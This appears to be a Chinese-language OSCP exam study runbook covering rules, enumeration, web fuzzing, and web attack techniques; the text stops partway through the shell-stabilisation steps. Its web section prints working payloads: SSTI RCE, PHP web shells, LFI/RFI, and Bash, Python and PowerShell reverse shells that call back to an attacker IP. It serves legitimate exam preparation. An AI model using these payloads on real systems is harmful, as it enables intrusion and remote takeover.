# OSCP 複習筆記

## 考場首頁：先拿分，再補完整性

> 這份筆記是「考場 runbook」，不是從頭讀到尾的教材。考場先看本頁、[第 0 章](#sec-0)、[第 12 章](#sec-12)、[第 1 章](#sec-1)、[第 6 章](#sec-6)、[第 7 章](#sec-7)、[第 9 章](#sec-9)、[第 13 章](#sec-13)。Web 與個別漏洞則依線索跳到[第 2 章](#sec-2)。

### 分數與完成狀態

| 區域 | 滿分 | 現場要追蹤的結果 |
| :--- | :---: | :--- |
| 3 台獨立機器 | 60 | 每台 initial access、privilege escalation、`local.txt`、`proof.txt` |
| AD 題組（3 台） | 40 | Machine 1、Machine 2、DC；每一步的帳密來源與橫向移動證據 |
| 合格線 | 70 | 依控制台實際 objectives 記分，不要只以「拿到 shell」判斷完成 |
### 考場閱讀順序

1. [規則、限制與筆記使用方式](#sec-0)
2. [通用解題策略與每台機器迴圈](#sec-12)
3. [枚舉](#sec-1) → [Web / 初始存取](#sec-2) → [密碼與憑證](#sec-5)
4. 拿到 shell 後看[權限提升](#sec-6)，AD 題組看[Active Directory](#sec-7)
5. 需要內網時看[Pivot / Tunnel](#sec-9)，卡關時看[排錯清單](#sec-13)
6. proof 與證據完成後，依你的 SysReptor template 補[報告必要資訊](#sec-14)
### 技術內容的優先級

- **核心拿分**：枚舉、Web/服務初始存取、Linux/Windows 提權、AD 橫向移動、Pivot、proof 與證據。
- **依線索使用**：SNMP、JDWP、GPO、SQLi、client-side、特殊服務 exploit。
- **低優先附錄**：持久化、Golden/Silver Ticket、Delegation、DNS tunneling、複雜 AV evasion。除非控制台目標或攻擊鏈明確要求，否則不要先投入時間。

### 完整章節索引（保留穩定編號，考場依首頁路徑跳轉）

**核心流程與拿分**

- [0. 考試安全線與使用方式](#sec-0)
- [1. 枚舉](#sec-1)
- [2. Web 初始存取](#sec-2)
- [5. 密碼與憑證](#sec-5)
- [6. Linux / Windows 權限提升](#sec-6)
- [7. Active Directory](#sec-7)
- [8. Shell 後的憑證回收](#sec-8)
- [9. Pivot、Tunnel 與傳輸](#sec-9)
- [12. 通用解題策略](#sec-12)
- [13. 卡關排錯](#sec-13)
- [14. SysReptor 交付證據](#sec-14)

**依線索跳轉**

- [3. Client-Side Attacks](#sec-3)
- [11. 非 AD 橫向移動](#sec-11)

**低優先補充**

- [4. Antivirus Evasion](#sec-4)
- [10. Metasploit](#sec-10)

---

<a id="sec-0"></a>

## 0. 考試安全線與使用方式

### 0.1 考前一定要重讀官方規則
官方規則會變，考前一天要再確認一次：
- [OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)（官方頁面顯示 2026-04-20 更新）
- [OSCP+ Exam FAQ](https://help.offsec.com/hc/en-us/articles/4412170923924-OSCP-Exam-FAQ)

目前筆記採用的考試安全線：
- **分數結構**：3 台獨立機器共 60 分（每台 initial access 10 + privesc 10），1 組 AD 共 40 分；70/100 通過。AD 題組會提供一組帳密，偏 assumed breach。
- **不得使用 AI chatbot**：考試與報告撰寫階段都不要用 ChatGPT/KAI/其他 LLM。
- **不得使用自動化利用工具**：`sqlmap`, `SQLninja`, `db_autopwn`, `browser_autopwn` 等屬於高風險/禁用類型。
- **不得做 spoofing/poisoning**：官方明列 IP/ARP/DNS/NBNS spoofing 禁止。
- **Metasploit/Meterpreter 受限**：Metasploit module 與 Meterpreter payload 只能鎖定一台目標；一旦使用就不能換目標，也不能用 Metasploit 做 pivot。`msfvenom` 與 `multi/handler` 可用，但 Meterpreter payload 仍只限一台。
- **proof 交付很嚴格**：`local.txt`/`proof.txt` 必須在考試控制台提交，報告截圖也要包含互動式 shell 中的 `cat`/`type` 輸出與 `ip addr`/`ifconfig`/`ipconfig`。Web shell 讀到 proof 不算合格截圖。

### 0.2 課程有教不等於考試無限制
OffSec FAQ 說課程內容都可能出現在考試，但仍必須遵守 Exam Guide 的限制。把技巧分成三類：

| 技巧/工具 | 考試狀態 | 考場用法 |
| :--- | :--- | :--- |
| `.library-ms` + WebDAV + `.lnk` client-side shell | **可用，但限明確 client-side 情境** | 題目有互動目標時使用；不搭配 spoofing/poisoning |
| Responder / Net-NTLMv2 capture | **工具可用，但 poisoning/spoofing 不可用** | 只做 direct auth capture 與離線破解 |
| Metasploit `autoroute` / Metasploit pivot | **不可用** | Pivot 改用 Ligolo-ng/chisel/SSH/socat/proxychains |
| Meterpreter payload | **受限：只能一台目標** | 優先用一般 shell；用前先決定鎖定目標 |
| `sqlmap` | **不可用** | 改走手動 SQLi |
| Golden/Silver Ticket、後門、Run key、Sticky Keys | **不是預設拿分路徑** | 只有官方當期規則允許且題目/攻擊鏈明確需要時才考慮；否則跳過 |

### 0.3 這份筆記怎麼用
- **考場優先順序**：先跑第 1 章枚舉，拿 shell 後立刻看第 6 章提權；遇到 AD 看第 7 章；有內網再看第 9 章；卡住看第 13 章；拿旗就立刻依第 14 章留證據。
- **練習模式**：第 3、4、8、10 章偏技巧補充；考場先用可重現、低風險、符合規則的路線。
- **筆記不要當作直線劇本**：每個 box 都要在「服務 -> 版本/功能 -> 憑證/檔案 -> 利用途徑 -> 提權」之間反覆迭代。
- **工作區照你的習慣即可**：不要求固定資料夾、fork terminal 或本 repo scripts；只要能快速回看掃描、命令、loot 與證據即可。

### 0.4 破碎時間練習法
時間不完整時，不要每次從零開始。每次練習結束前寫下「下一個可直接執行的指令」。

- **15 分鐘**：重讀上次筆記、確認開放 port、補一個服務的版本/目錄/匿名存取。
- **30 分鐘**：針對一個假設做完整驗證，例如「SMB 是否有可讀 share」或「Web 是否有 upload/LFI」。
- **60 分鐘**：只做一條攻擊鏈，例如「Web -> shell」或「低權限 shell -> root/Admin」。
- **收尾 3 分鐘**：更新帳密表、loot 路徑、已試過的 payload、下一步指令。

### 0.5 每台機器作戰模板
```text
Target:
OS/Role:
Open ports:
Interesting files/URLs/shares:
Credentials found:
Initial access hypothesis:
Privilege escalation hypothesis:
Next exact command:
Evidence needed:
```

> 這張卡片是為了減少遺漏，不是要求你改變既有工作流。至少保留 `Target`、開放服務、已找到的 credentials、下一個假設與 evidence 狀態。

### 0.6 每 20 分鐘卡關循環
1. 重新看 `nmap -p-`，確認沒有漏非標準 port。
2. 重新看服務版本與首頁原始碼，找出「功能」而不是只找 CVE。
3. 把找到的帳密噴到 SSH/SMB/WinRM/Web login，但注意鎖定政策。
4. 已有 shell 就重新跑本機枚舉：使用者、群組、權限、服務、排程、敏感檔。
5. 寫下「已排除」與「下一個假設」，避免同一件事試五遍。

### 0.7 拿到 flag 後的固定動作
1. 在互動式 shell 中從原始位置讀取 `local.txt` / `proof.txt`。
2. 同一組證據畫面補上目標 IP（Linux 用 `ip addr` / `ifconfig`，Windows 用 `ipconfig`）。
3. 立即提交控制台，並在目標總表勾選檔案、截圖與 objective。
4. 記下取得權限的帳號、命令、憑證來源與是否修改 exploit；不要等到最後才回憶。

---

<a id="sec-1"></a>

## 1. 枚舉階段 (Enumeration)

### 1.0 每台機器的基礎枚舉流程
1. **先找完整攻擊面**：快速掃描 + 全 port 掃描並行，HTTP/SMB/SNMP 先手動看。
2. **把服務轉成假設**：不要只記 `80/tcp open`，要記「IIS + ASPX -> 可能 MSSQL/Windows」、「WordPress -> plugin/user/password reuse」。
3. **所有 loot 都回收再利用**：檔名、作者、mail、username、DB 帳密、hash 都放進 user/pass 清單。
4. **每 20 分鐘回看掃描結果**：新拿到的 creds 要重新測 SMB/WinRM/SSH/Web login。

| Port/Service | 優先檢查 | 常用指令 |
| :--- | :--- | :--- |
| 21 FTP | anonymous、可寫目錄、是否連到 web root | `ftp anonymous@<IP>` |
| 22 SSH | 帳密重用、私鑰、弱密碼最後再爆 | `ssh <USER>@<IP>` |
| 25 SMTP | `VRFY`/`EXPN` 使用者枚舉、寄送 client-side payload | `nc -nv <IP> 25` |
| 53 DNS | zone transfer、子網域 | `dig axfr @<IP> <domain>` |
| 80/443 Web | 技術棧、目錄、參數、登入、上傳、LFI/SQLi/RCE | `whatweb`, `feroxbuster`, `nikto` |
| 111/2049 NFS | exports、no_root_squash、敏感檔 | `showmount -e <IP>` |
| 139/445 SMB | anonymous share、使用者、可寫 share、SMB signing | `smbclient -L //<IP>/ -N`, `nxc smb <IP> --shares` |
| 161 UDP SNMP | community string、process、users、routes | `onesixtyone`, `snmpwalk`, `snmp-check` |
| 3306/1433 DB | 預設/重用帳密、資料庫內 creds、寫檔/RCE | `mysql`, `impacket-mssqlclient` |
| 3389 RDP | 已有 Windows 帳密時驗證 GUI access | `xfreerdp3 /u:<USER> /p:<PASS> /v:<IP>` |
| 5985/5986 WinRM | 已有 Windows 帳密/hash 時拿 shell | `evil-winrm -i <IP> -u <USER> -p <PASS>` |

### Nmap 指令集
Nmap 是所有攻擊的起點，掃描速度與準確度（隱蔽性）的平衡是關鍵。
- **存活主機掃描 (Ping Sweep)**: `nmap -sn <subnet/24>` (不掃 Port，僅確認主機存活)。
- **快速掃描前 1000 Port**: `nmap -T4 -F <target>` (`-T4` 加速，`-F` 僅掃描常用 Port)。
- **基礎掃描 (TCP SYN)**: `nmap -sS <target>` (最常用，半開放掃描較隱蔽)。
- **TCP Connect 掃描**: `nmap -sT <target>` 
  - **提示**: 使用 `proxychains` 時「必須」使用 `-sT`，因為 SYN 掃描無法通過 SOCKS 代理。
- **兩階段 TCP 掃描 (推薦)**:
  1. 先找 port: `sudo nmap -p- --min-rate 5000 -oN scans/allports.txt <target>`
  2. 再對開放 port 做版本/腳本: `sudo nmap -sCV -p <ports> -oN scans/svc.txt <target>`
- **全方位掃描 (對已知 ports 使用)**: `nmap -A -v -p <ports> <target>` (啟用 -sV, -sC, -O 與 traceroute)。
- **掃描所有 Port (背景執行)**: `nmap -p- -T4 <target> -oN full_scan.txt` (務必在背景跑一次全 Port，避免遺漏非標準 Port 的服務)。
- **UDP 掃描**: `nmap -sU --top-ports 20 <target>` (UDP 很慢，優先掃描前 20 個常見 Port 如 DNS, SNMP, DHCP)。
- **輸出格式化**:
    - 儲存所有格式 (-oA): `nmap <target> -oA scan_results` (產出 .nmap, .gnmap, .xml，方便後續工具如 `searchsploit` 調用)。
- **NSE 腳本引擎 (實戰點名)**:
  - 掃描常見漏洞: `nmap --script "vuln" <target>`
  - HTTP 枚舉: `nmap --script http-enum <target>`
  - 預設帳密/暴力破解腳本: `nmap --script http-brute -p 80 <target>`（只針對單一服務、少量帳密、確認沒有 lockout 風險時使用）

### Windows 環境枚舉 (無 Nmap 時)
當你已經在內網一台 Windows 機器上，想要探測其他主機但不能下載工具時：
- **測試單一 Port 連線**: 
  ```powershell
  Test-NetConnection -ComputerName <IP> -Port <Port>
  ```
- **PowerShell 簡易 Port Scan**:
  ```powershell
  # 掃描 80, 443, 445 等關鍵 Port
  80,443,445 | % { $t = New-Object Net.Sockets.TcpClient; $t.Connect("10.10.10.1", $_); if($t.Connected) { "Port $_ is OPEN" } } 2>$null
  ```

### SMB/NetBIOS 枚舉 (TCP 139, 445)
SMB 是 Windows 環境提權與橫向移動的「大門」。
- **版本偵測 (決定攻擊方向)**: `nmap -p 445 --script smb-os-discovery <target>`
- **Null Session 測試 (匿名存取)**:
    - `rpcclient -U "" <IP>` (按 Enter 不輸密碼，若成功可執行 `enumdomusers` 獲取使用者清單)。
- **SMBClient 常用指令**:
    - 列出共享: `smbclient -L //<IP>/ -N` (`-N` 無密碼，如果遇到問題可嘗試省略 `-L`)
    - 遞迴下載所有檔案: `smbclient //<IP>/<share> -N -c "prompt OFF; recurse ON; mget *"`
- **CrackMapExec (現代化工具)**:
    - `nxc smb <IP> --shares` (檢查是否有可讀寫的共享目錄)。

### SNMP 枚舉 (UDP 161)

#### 核心心智模型
| SNMP 概念 | 類比 | 正確理解 |
| :--- | :--- | :--- |
| OID | IP address | SNMP tree 中某筆資料的數字地址，例如 `.1.3.6.1.2.1.1.5.0` |
| Symbolic OID | Domain name | OID 的可讀名稱，例如 `SNMPv2-MIB::sysName.0` |
| MIB | DNS 對照表 + API schema | 將數字 OID 對應到名稱，並說明型別、table/index、存取方式與用途 |
| Value | 該主機/服務回傳的內容 | 真正存放在目標 SNMP agent 上的值 |

MIB 位於 Kali 端，主要負責「翻譯與解釋」。安裝 MIB 不會解鎖目標或增加資料；沒有 MIB 仍可用 numeric OID 查詢。

#### OSCP SNMP 枚舉流程
```bash
# 1. 找 community string
onesixtyone -c /usr/share/wordlists/metasploit/snmp_default_pass.txt <IP>

# 2. Quick pass；方便閱讀，但不能視為完整結果
snmp-check <IP> -c <community>

# 3. 從 .1 走完整個「允許讀取」的 OID tree，包含 enterprise/vendor subtree
snmpwalk -v1 -c <community> <IP> .1 | tee snmpwalk-all.txt
# 若目標支援 v2c，可再試：
snmpwalk -v2c -c <community> <IP> .1 | tee snmpwalk-all-v2c.txt

# 4. 搜尋憑證、命令參數、使用者與攻擊面
grep -iE 'pass|pwd|secret|token|key|user|login|command|args|extend|route|software' snmpwalk-all*.txt

# 5. 若是 Net-SNMP，特查 extend subtree
snmpwalk -v1 -c <community> <IP> NET-SNMP-EXTEND-MIB::nsExtendObjects

# 6. 沒有 MIB／名稱無法解析時，用 numeric fallback
snmpwalk -v1 -c <community> -On <IP> .1.3.6.1.4.1.8072.1.3.2
```

指定 `.1` 很重要：省略 OID 時，`snmpwalk` 預設通常只走標準 `mib-2`（`.1.3.6.1.2.1`），可能漏掉 `.1.3.6.1.4.1` enterprise/vendor 資料。

#### Net-SNMP `extend` 怎麼理解
`NET-SNMP-EXTEND-MIB::nsExtendObjects` 不是單一客製欄位，而是 Net-SNMP 預先定義的 **extension 資料夾/subtree**：
```text
nsExtendObjects
└── 管理員設定的 extension，例如 reset-password
    ├── nsExtendToken       名稱
    ├── nsExtendCommand     執行檔
    ├── nsExtendArgs        命令列參數
    └── nsExtendOutput...   執行結果
```

管理員可在 `snmpd.conf` 設定：
```text
extend NAME PROGRAM ARGUMENTS
```
因此可以把它近似理解成「讓管理員把客製化程式/監控結果掛進 SNMP tree 的標準容器」。真正客製化的是 extension entry；`nsExtendObjects` 和 `nsExtendArgs` 等欄位結構本身由 Net-SNMP 定義。

若密碼被寫進 `ARGUMENTS`，read-only community 也可能透過 `nsExtendArgs` 讀到。考場記憶句：**UDP 161 -> community -> `snmp-check` 快看 -> `snmpwalk ... .1` 全走 -> grep secrets -> 特查 extend -> 將帳密測試所有合理登入面。**

### 檔案元數據分析 (Metadata Analysis)
當透過 Web 或 SMB 獲得文件 (PDF, Word, Excel, JPG) 時，務必檢查元數據。
- **Exiftool**:
    - **查看所有資訊**: `exiftool <filename>`
    - **找出作者/建立者**: `exiftool <filename> | grep -iE "Author|Creator|Producer"`
    - **用途**: 取得的姓名或帳號可加入 **Username List**，用於密碼攻擊 (Password Attacks) 或作為釣魚目標。

---

<a id="sec-2"></a>

## 2. Web 應用程式滲透 (Web App Pentesting)

### 2.0 Web 線索決策卡：功能比 CVE 先行

| 看到的線索 | 先確認 | 成功後主線 |
| :--- | :--- | :--- |
| Login / admin panel | request method、欄位、錯誤訊息、預設帳密、session | 手動 auth bypass、credential reuse、功能列舉 |
| ASP.NET / MSSQL / database error | 是否能控制 query、DB user/role、是否可用 `xp_cmdshell` | 先用 `whoami` / ping 驗證，再建立 shell |
| Upload / import / template editor | 副檔名、MIME、magic bytes、儲存路徑、是否會解析 | web shell、反向 shell、設定檔或 template abuse |
| `page=` / `file=` / `path=` | path traversal、`php://filter`、log/config/SSH key | 先讀 source/config，確認權限後再追 RCE |
| Search / ping / diagnostic function | `;`、`&&`、`\| `、參數編碼與輸出差異 | 先執行 `id` / `whoami`，再換穩定 shell |
| `{{7*7}}` 或模板錯誤 | template engine、輸入上下文、escaping | 先確認 SSTI，再用最小 command 測試 |
| Directory listing / backup / `.git` | old、bak、zip、config、DB dump、commit history | 下載、解壓、grep secrets、回噴登入面 |
| JS / API / hidden route | endpoint、參數、token、角色檢查、HTTP method | Burp Repeater 固定 request，再做精準 fuzz |

Web 攻擊固定順序：

1. 技術棧與版本。
2. 首頁、原始碼、JS、robots、sitemap、login、upload、search。
3. 目錄與 endpoint discovery；處理 wildcard 200/302。
4. 對每個參數測錯誤、邊界、引號、編碼與輸入反射。
5. 先用 `id` / `whoami` / `ping` 驗證，再投入完整 reverse shell。
6. 拿到帳密或 source 後，回到 SSH、SMB、WinRM、RDP、DB 與 Web login 交叉驗證。

### 目錄爆破與 Fuzzing (feroxbuster / ffuf / gobuster)
實戰建議：**`feroxbuster` 當預設目錄枚舉，`ffuf` 做精準 fuzz，`gobuster` 當穩定備用 baseline**。

| 工具 | 強項 | 適合情境 |
| :--- | :--- | :--- |
| `feroxbuster` | 遞迴目錄枚舉好用、預設體驗佳 | Web 初始枚舉、一路往深層目錄挖 |
| `ffuf` | 彈性最高、filter 很強、速度快 | 參數、vhost、header、POST body fuzz |
| `gobuster` | 簡單穩定、語法直覺 | 快速 baseline、輸出太吵時交叉確認 |

#### Web wordlist 使用順序
傳統目錄、API endpoint、CMS 檔案名需要的字典不一樣；先小而準，再依目標型態放大。

| 順序 | 情境 | 字典 | 用法 |
| :-- | :--- | :--- | :--- |
| 1 | 快速 baseline | `/usr/share/seclists/Discovery/Web-Content/common.txt` | 先確認基本路徑、避免一開始就掃太久 |
| 2 | 一般目錄 | `/usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt` | 找常見資料夾與功能入口 |
| 3 | 檔名 / endpoint words | `/usr/share/seclists/Discovery/Web-Content/raft-small-words.txt` | 找短字詞路徑、狀態頁、功能名稱、API 動詞/名詞 |
| 4 | API route | `/usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt` | 專打常見 API base path 底下的 endpoint |
| 5 | 第一輪很薄或目標較大 | `/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt` | deep pass，時間夠再跑 |
| 6 | words 小字典沒中 | `/usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt` | endpoint / 檔名放大版 |
| 7 | 傳統 DirBuster baseline | `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt` | 舊式 web/CMS 補掃；比 `dirb big` 更常用 |

API 類 endpoint 優先用 word list，不要只用 directory list。先從已知 base path 或 JS/form 看到的路徑往下 fuzz：
```bash
ffuf -u http://<IP>/<base>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt
ffuf -u http://<IP>/<base>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
```

- **第一輪用 feroxbuster**:
    - `feroxbuster -u http://<IP>/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt,html,bak,old,zip -k`
    - `feroxbuster -u http://<IP>/ -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt -x php,txt,html,bak,old,zip -k`
    - `small.txt` 只適合 quick pass；正式枚舉至少用 `raft-small-*` 或 `directory-list-2.3-medium.txt`，遇到 API 要換 `raft-*-words.txt` 或 `api/api-endpoints.txt`。
- **需要精準過濾或 fuzz 特定位置時用 ffuf**:
    - `ffuf -u http://<IP>/FUZZ -w <wordlist> -e .php,.txt,.html`
    - **API Endpoint Fuzzing**: `ffuf -u http://<IP>/<base>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt`
    - **Fuzzing URL 參數**: `ffuf -u http://<IP>/index.php?id=FUZZ -w <wordlist>`
    - **Fuzzing HTTP Header**: `ffuf -u http://<IP>/ -H "User-Agent: FUZZ" -w <wordlist>`
    - **Virtual Host Fuzzing**: `ffuf -u http://<IP>/ -H "Host: FUZZ.<domain>" -w <wordlist> -fs <filtered_size>`
- **需要穩定 baseline 時用 gobuster**:
    - `gobuster dir -u http://<IP>/ -w <wordlist> -x php,txt,html,bak,old,zip`
    - **若你平常已使用本 repo 腳本，可用它跑固定順序**（不是考場必要工作流）:
    - 一般 web：`./scripts/recon/web-enum.sh <IP> <out-dir> 80`
    - API / route fuzz：`./scripts/recon/web-enum.sh --profile api --tool ffuf <IP> <out-dir> <URL>`
    - Deep pass：`./scripts/recon/web-enum.sh --profile deep <IP> <out-dir> <URL>`
    - 指定單一字典：`./scripts/recon/web-enum.sh --tool ffuf --wordlist /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt <IP> <out-dir> <URL>`

### Web 枚舉輸出怎麼看
Web 工具輸出只是線索來源，不是結論。先把輸出轉成「技術棧、可訪問路徑、功能入口、可能憑證/原始碼」四類，再決定下一步。

- **WhatWeb tech line**: 版本、框架、Title，例如 Apache/PHP/CMS。
- **Interesting common paths**: `.git`, `robots.txt`, `sitemap.xml`, `.env`, `backup.*`, `admin`, `login`, `phpinfo.php`。
- **Landing page links/forms/scripts**: JS、表單 action、隱藏路徑；這通常比盲掃更有價值。
- **Directory Discovery Hits**: 非 404/有狀態碼的路徑；如果很薄，換 wordlist、調 extensions、處理 wildcard 200/302。

如果工具輸出沒東西，不代表沒 Web 洞，通常代表要改策略：手動瀏覽功能、看 JS、測登入/上傳/搜尋/匯入、做 vhost fuzz、或依技術棧調整副檔名。

### 弱點掃描 (Nikto)
- `nikto -h http://<IP>` (快速檢查常見漏洞、過時套件與設定錯誤)

### `.git` 泄漏下載
如果 Web 目錄可以存取 `.git/`，通常能還原原始碼、設定檔、歷史 commit，優先找 DB creds、API key、舊密碼與 hidden route。

- **快速確認**:
    - `curl -i http://<IP>/.git/HEAD`
    - `curl -i http://<IP>/.git/config`
    - `feroxbuster -u http://<IP>/ -w <wordlist> -x git,txt,bak,zip`
- **Kali 用 `uv` 建虛擬環境安裝**:
  ```bash
  uv venv
  source .venv/bin/activate
  uv pip install git-dumper
  uv pip install GitHacker
  ```
- **[arthaud/git-dumper](https://github.com/arthaud/git-dumper)**:
  ```bash
  git-dumper http://<IP>/.git/ loot/gitdump
  ```
- **[wangyihang/githacker](https://github.com/wangyihang/githacker)**:
  ```bash
  githacker --url http://<IP>/.git/ --output-folder loot/githacker
  ```
- **還原後優先檢查**:
  ```bash
  cd loot/gitdump
  git log --oneline --all
  git status
  rg -i "pass|pwd|user|db|database|secret|key|token|api|config|admin" .
  git grep -i "pass\|secret\|token\|key" $(git rev-list --all)
  ```

### CMS 枚舉 (WpScan / Droopescan)
- **WordPress (WpScan)**:
    - 基礎枚舉: `wpscan --url http://<IP>/blog`
    - 枚舉使用者: `wpscan --url http://<IP>/blog -e u`
    - 枚舉漏洞外掛: `wpscan --url http://<IP>/blog -e vp --plugins-detection aggressive`
    - 密碼爆破: `wpscan --url http://<IP>/blog -U users.txt -P rockyou.txt`
- **Drupal (Droopescan)**:
    - `droopescan scan drupal -u http://<IP>`

### Server-Side Template Injection (SSTI)
- **原理**: 當應用程式將使用者輸入直接嵌入樣板引擎 (如 Jinja2, Mako) 時發生。
- **偵測**: 輸入 `{{7*7}}` 或 `${7*7}`，若結果顯示 `49` 則可能存在漏洞。
- **Jinja2 (Python) RCE Payload**:
  ```python
  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
  ```

### Web 技術偵測 (WhatWeb)
- `whatweb http://<IP>` (識別 CMS、版本、伺服器類型、外掛與相關 URL)

### Web 爬蟲與 API 發現 (GoSpider)
- `gospider -s http://<IP> -c 10 -d 1`
- **用途**: 自動找出所有子目錄、外部連結、API Endpoint 以及可能的敏感檔案路徑。

### Pattern 模式掃描 (針對 API 或特定格式)
    - 當你需要測試如 `api/v1`, `api/v2` 或 `admin_v1` 等路徑時使用。
    - **1. 建立 pattern 檔案 (例如 `patterns.txt`):**
      ```text
      {GOBUSTER}/v1
      {GOBUSTER}/v2
      {GOBUSTER}_backup
      {GOBUSTER}.old
      ```
    - **2. 執行指令:**
      `gobuster dir -u <URL> -w <wordlist> -p patterns.txt`
    - **效果**: 如果 wordlist 裡有 `user`，它會自動測試 `user/v1`, `user/v2`, `user_backup` 等路徑。
- **常用參數**:
    - `-x`: 指定副檔名。**務必根據 Wappalyzer/WhatWeb 偵測結果調整**。
      - **通用/高價值**: `txt,html,pdf,php,bak,old,zip,7z,rar,tar.gz,sql,db,conf,ini,log` (找備份、原始碼、配置、日誌)。
      - **Windows/IIS**: `asp,aspx,ashx,asmx,config`。
      - **Java/Tomcat**: `jsp,jspx,do,action`。
      - **Linux/Shell**: `sh,pl,py`。
      - **現代 Web/API**: `json,xml,yml`。
    - `-k`: 忽略 SSL 憑證錯誤。
    - `-t`: 指定線程數 (預設 10)。

### File Inclusion (LFI/RFI)
- **PHP Wrappers (神器)**:
    - **讀取原始碼 (`php://filter`)**:
        - 用途: 當直接讀取 `config.php` 只會看到空白 (因為被執行了)，用這個技巧轉成 Base64 讀回來解碼。
        - Payload:
          ```text
          http://target/index.php?page=php://filter/convert.base64-encode/resource=index.php
          http://target/index.php?page=php://filter/convert.base64-encode/resource=config.php
          ```
    - **執行代碼 RCE (`data://`)**:
        - 用途: 需 `allow_url_include = On`。直接在 URL 中嵌入 PHP web shell。
        - Payload (Base64 內容為 `<?php system($_GET['cmd']); ?>`):
          ```text
          http://target/index.php?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+&cmd=whoami
          ```
- **RFI (Remote File Inclusion)**:
    - 用途: 需 `allow_url_include = On`。讓伺服器去執行你自己架設的 Web Server 上的惡意檔案。
    - 步驟:
        1. 本地架站: `python3 -m http.server 80` (目錄下放 `shell.php`)
        2. 觸發: `http://target/index.php?page=http://<attacker-ip>/shell.php`
- **LFI Log Poisoning (日誌毒化)**:
    - 如果無法使用 data wrapper，可嘗試將 PHP code 寫入 User-Agent 或 URL，讓其被記錄到 Apache/Nginx log，再透過 LFI 讀取 log 檔觸發執行。

### File Upload (檔案上傳漏洞)
- **目標**: 上傳 Web Shell 以執行指令。
- **繞過技巧**:
    - **副檔名繞過 (Blacklist)**: 嘗試 `.php5`, `.phtml`, `.shtml`, `.php.jpg` (Double Extension)。
    - **Content-Type 繞過**: 使用 Burp Suite 攔截，將 `Content-Type` 改為 `image/jpeg`。
    - **Magic Bytes 繞過**: 在檔案開頭加入 `GIF89a;` (偽裝成 GIF 圖片)。
    - **路徑遍歷上傳**: 檔名設為 `../../shell.php` 試圖寫入 Web Root 以外或覆蓋關鍵檔案 (如 `/etc/passwd`)。
- **常用 Web Shells**:
    - **PHP One-liner (簡易版)**:
      ```php
      <?php system($_GET['cmd']); ?>
      ```
      用法: `http://target/shell.php?cmd=whoami`
    - **PHP Reverse Shell (完整版)**:
      使用 [PentestMonkey's Script](https://github.com/pentestmonkey/php-reverse-shell) (需修改 IP/Port)。
    - **MSFVenom 產生**:
      `msfvenom -p php/reverse_php LHOST=<IP/Iface> LPORT=<PORT> -f raw > shell.php`

### Command Injection (命令注入)
- **原理**: 應用程式直接將使用者輸入帶入系統 Shell 執行。
- **常用連接符 (Linux/Windows)**:
    - `;` (分號，Linux 常用) -> `cmd1; cmd2` (執行 cmd1 後執行 cmd2)
    - `&&` (AND) -> `cmd1 && cmd2` (cmd1 成功才執行 cmd2)
    - `||` (OR) -> `cmd1 || cmd2` (cmd1 失敗才執行 cmd2，常用於繞過檢查)
    - `|` (Pipe) -> `cmd1 | cmd2` (將 cmd1 輸出給 cmd2)
    - `$()` 或 `` ` `` (Backticks, Linux) -> `echo $(whoami)` (執行結果作為參數)
- **範例**:
    - 目標 URL: `http://target/ping.php?ip=127.0.0.1`
    - 攻擊 Payload: `127.0.0.1; id` 或 `127.0.0.1 && cat /etc/passwd`
- **Reverse Shell One-liner (注入後取得權限)**:
    - 線上好用工具: https://www.revshells.com/
    - **Bash**:
      ```bash
      bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
      ```
    - **Python**:
      ```python
      python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<IP>",<PORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
      ```
    - **PowerShell (Windows)**:
      ```powershell
      powershell -c "$client = New-Object System.Net.Sockets.TCPClient('<IP>',<PORT>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
      ```

#### Linux Reverse Shell 升級成完整互動式終端
拿到 Linux `/bin/sh` 或很陽春的 reverse shell 後，先穩定成可用的 TTY，這樣 `su`、`sudo`、`vim`、`less`、方向鍵與 Ctrl+C 才比較正常。

1. **目標 shell 內產生 PTY**：
   ```bash
   python3 -c 'import pty;pty.spawn("/bin/bash")'
   ```
   若沒有 `python3`，依序試：
   ```bash
   python -c 'import pty;pty.spawn("/bin/bash")'
   script -qc /bin/bash /dev/null
   /bin/bash -i
   ```

2. **目標 shell 內設定終端類型**：
   ```bash
   export TERM=xterm
   export SHELL=/bin/bash
   ```

3. **在 Kali 的 nc 視窗按 `Ctrl+Z`**：暫停目前 reverse shell，把它丟到背景。

4. **Kali 本機終端設定 raw mode 並拉回 foreground**：
   ```bash
   stty raw -echo; fg
   ```
   畫面回來後按一次 `Enter`。若輸入看起來怪怪的，先打：
   ```bash
   reset
   ```

5. **同步視窗大小，避免 `vim`/`less` 版面錯亂**：
   Kali 本機先看尺寸：
   ```bash
   stty size
   ```
   目標 shell 內套用，數字依本機輸出替換：
   ```bash
   stty rows <ROWS> columns <COLS>
   ```

6. **快速確認**：
   ```bash
   tty
   echo $TERM
   id
   ```

備用技巧：
- Listener 可以先用 `rlwrap` 增加歷史紀錄與方向鍵體驗：
  ```bash
